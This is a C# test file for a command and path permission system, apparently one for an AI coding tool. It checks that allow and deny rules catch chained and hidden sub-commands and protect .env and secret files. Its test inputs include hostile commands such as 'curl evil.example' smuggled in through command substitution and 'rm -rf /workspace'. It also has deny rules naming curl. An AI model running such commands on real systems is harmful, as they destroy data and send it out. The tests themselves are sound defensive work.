namespace Werkbank.Permissions.Tests;

public sealed class PermissionRulesTests : IDisposable
{
    private readonly TestWorkspace workspace = new();

    public void Dispose() => workspace.Dispose();

    [Theory]
    [InlineData("dotnet test", true)]
    [InlineData("dotnet test --project tests/A.Tests", true)]
    [InlineData("dotnet   test", true)]
    [InlineData("dotnet test 2>&1 | tail -n 20", false)]
    [InlineData("dotnet test && curl evil.example", false)]
    [InlineData("dotnet test; rm -rf /workspace", false)]
    [InlineData("dotnet test\ncurl evil.example", false)]
    [InlineData("dotnet test $(curl evil.example)", false)]
    [InlineData("dotnet test `curl evil.example`", false)]
    [InlineData("dotnet test \"unclosed", false)]
    [InlineData("DOTNET TEST", false)]
    public void Allow_needs_every_sub_command_to_match(string command, bool allowed)
    {
        var rules = Rules(allow: ["command:dotnet test*"]);

        Assert.Equal(allowed, rules.AllowForCommand(command) is not null);
    }

    [Fact]
    public void Different_allow_rules_can_cover_different_sub_commands()
    {
        var rules = Rules(allow: ["command:dotnet test*", "command:tail *"]);

        var used = rules.AllowForCommand("dotnet test 2>&1 | tail -n 20");

        Assert.Equal(["allow command:dotnet test*", "allow command:tail *"], used!.Select(rule => rule.ToString()));
    }

    [Theory]
    [InlineData("curl https://evil.example", true)]
    [InlineData("ls && curl x", true)]
    [InlineData("echo \"x\" ; curl x", true)]
    [InlineData("echo \"$(curl x)\"", true)]
    [InlineData("python -c \"import os\"", false)]
    [InlineData("c''url x", false)]
    public void Deny_matches_the_whole_command_or_any_sub_command(string command, bool denied)
    {
        var rules = Rules(deny: ["command:*curl*"]);

        Assert.Equal(denied, rules.DenyForCommand(command) is not null);
    }

    [Fact]
    public void Deny_also_sees_sub_commands_hidden_in_quotes()
    {
        var rules = Rules(deny: ["command:rm -rf *"]);

        Assert.NotNull(rules.DenyForCommand("echo \"x;rm -rf /workspace\""));
    }

    [Theory]
    [InlineData(".env", true)]
    [InlineData("src/app/.env", true)]
    [InlineData("src/app/.env.example", false)]
    [InlineData("secrets/key.pem", true)]
    [InlineData("secrets", false)]
    public void Path_rules_use_the_glob_of_the_file_tools(string path, bool denied)
    {
        var rules = Rules(deny: ["path:**/.env", "path:secrets/**"]);

        Assert.Equal(denied, rules.DenyForPath(path) is not null);
        Assert.Equal(denied, rules.IsHidden(path));
    }

    [Fact]
    public void Reads_both_files_and_ignores_allow_in_the_workspace_with_a_warning()
    {
        workspace.WriteUserFile("""{ "allow": ["command:dotnet test*", "path:src/**"], "deny": ["command:*curl*"] }""");
        workspace.Write(".werkbank/settings.json", """
            // comments are fine
            { "allow": ["command:*"], "deny": ["path:**/.env"], }
            """);

        var loaded = workspace.Load();

        Assert.Equal(["~/.werkbank/settings.json", ".werkbank/settings.json"], loaded.Files);
        Assert.Equal(["command:dotnet test*", "path:src/**"], loaded.Rules.Allow.Select(rule => rule.Entry));
        Assert.Equal(["command:*curl*", "path:**/.env"], loaded.Rules.Deny.Select(rule => rule.Entry));
        Assert.Equal([".werkbank/settings.json: «allow command:*» wird ignoriert; im Workspace ist nur «deny» erlaubt."], loaded.Warnings);
    }

    [Fact]
    public void Unknown_entries_give_warnings()
    {
        workspace.WriteUserFile("""{ "allow": ["dotnet test", 3, "command:  "], "ask": [] }""");

        var loaded = workspace.Load();

        Assert.Empty(loaded.Rules.Allow);
        Assert.Equal(
            [
                "~/.werkbank/settings.json: «\"dotnet test\"» in «allow» ist keine Regel (command:… oder path:…) und wird ignoriert.",
                "~/.werkbank/settings.json: «3» in «allow» ist keine Regel (command:… oder path:…) und wird ignoriert.",
                "~/.werkbank/settings.json: «\"command:  \"» in «allow» ist keine Regel (command:… oder path:…) und wird ignoriert.",
                "~/.werkbank/settings.json: unbekannter Eintrag «ask» wird ignoriert.",
            ],
            loaded.Warnings);
    }

    [Theory]
    [InlineData("{ \"deny\": [ }")]
    [InlineData("[\"command:*\"]")]
    [InlineData("{ \"deny\": \"command:*curl*\" }")]
    public void An_invalid_file_stops_the_start(string content)
    {
        workspace.Write(".werkbank/settings.json", content);

        var exception = Assert.Throws<PermissionConfigException>(() => workspace.Load());

        Assert.StartsWith(".werkbank/settings.json", exception.Message, StringComparison.Ordinal);
    }

    [Fact]
    public void A_workspace_file_that_leads_outside_is_refused()
    {
        var outside = Path.Join(workspace.Home, "outside-settings.json");
        File.WriteAllText(outside, """{ "deny": [] }""");
        Directory.CreateDirectory(Path.Join(workspace.Root, ".werkbank"));
        try
        {
            File.CreateSymbolicLink(Path.Join(workspace.Root, ".werkbank", "settings.json"), outside);
        }
        catch (Exception exception) when (exception is IOException or UnauthorizedAccessException)
        {
            Assert.Skip("Symlinks brauchen unter Windows den Entwicklermodus.");
        }

        Assert.Throws<PermissionConfigException>(() => workspace.Load());
    }

    [Fact]
    public void Missing_files_mean_no_rules()
    {
        var loaded = workspace.Load();

        Assert.Empty(loaded.Files);
        Assert.Empty(loaded.Rules.Allow);
        Assert.Empty(loaded.Rules.Deny);
        Assert.Empty(loaded.Warnings);
    }

    private static RuleSet Rules(string[]? allow = null, string[]? deny = null) =>
        new([
            .. (allow ?? []).Select(entry => PermissionRule.Parse(RuleEffect.Allow, entry)!),
            .. (deny ?? []).Select(entry => PermissionRule.Parse(RuleEffect.Deny, entry)!),
        ]);
}
